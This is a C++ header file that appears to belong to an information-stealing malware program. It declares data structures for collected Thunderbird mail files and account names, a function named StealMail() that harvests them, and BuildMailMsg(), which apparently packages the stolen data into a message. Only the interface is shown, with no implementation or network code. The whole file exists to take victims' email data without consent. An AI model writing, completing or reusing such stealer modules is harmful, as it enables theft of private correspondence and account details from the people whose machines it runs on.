#pragma once
#include <string>
#include <vector>
#include <cstdint>

struct MailFile {
    std::string rel;  // "Mail/Thunderbird/<file>"
    std::vector<uint8_t> data;
};

struct MailOut {
    bool found = false;
    long nfiles = 0;
    long naccounts = 0;
    std::vector<std::string> accounts;  // preview "Thunderbird: user@mail.com"
    std::vector<MailFile> files;
    std::string summary;
};

MailOut StealMail();
std::string BuildMailMsg(const MailOut& m);
